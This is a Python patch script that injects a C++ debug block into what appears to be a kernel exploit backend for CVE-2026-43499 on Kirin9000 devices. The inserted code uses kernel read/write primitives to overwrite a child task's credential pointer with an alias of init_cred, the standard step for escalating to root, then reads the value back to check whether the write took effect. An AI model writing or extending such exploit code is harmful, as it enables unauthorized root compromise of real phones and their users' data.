#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GLK_CRED_RB: store init_cred's alias at child_task+0x800 and read the same
8 bytes back through the kread.  This separates the two remaining hypotheses:

  readback == 0xffffff80_037848d0  -> the slab store DID execute, so uid staying
                                      2000 means cred is not at +0x800;
  readback == something else       -> the store never executed on a slab target.
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            const int32_t cred_ok ='
assert ANCHOR in s

BLOCK = '''            /* Read back the cred slot after storing into it. */
            if (std::getenv("GLK_CRED_RB") != nullptr && !l5_oracle) {
                const uintptr_t ct = child_task + ghostlock::profile::task_cred_off();
                const uintptr_t want =
                        session.addresses.data_alias(session.addresses.init_cred_image_addr());
                const bool ok = l5_write(ct, want, "cred rb: store");
                const uint32_t lo = kread32(ct);
                const uint32_t hi = kread32(ct + 4);
                const uint64_t got = (static_cast<uint64_t>(hi) << 32) | lo;
                pr_success("L5 crb: write_ok=%d want=0x%016zx readback=0x%016llx => %s\\n",
                           static_cast<int>(ok), static_cast<size_t>(want),
                           static_cast<unsigned long long>(got),
                           (got == static_cast<uint64_t>(want))
                               ? "STORE EXECUTED (cred offset suspect)"
                               : "STORE DID NOT EXECUTE");
            }

'''
s = s.replace(ANCHOR, BLOCK + ANCHOR, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('GLK_CRED_RB added')
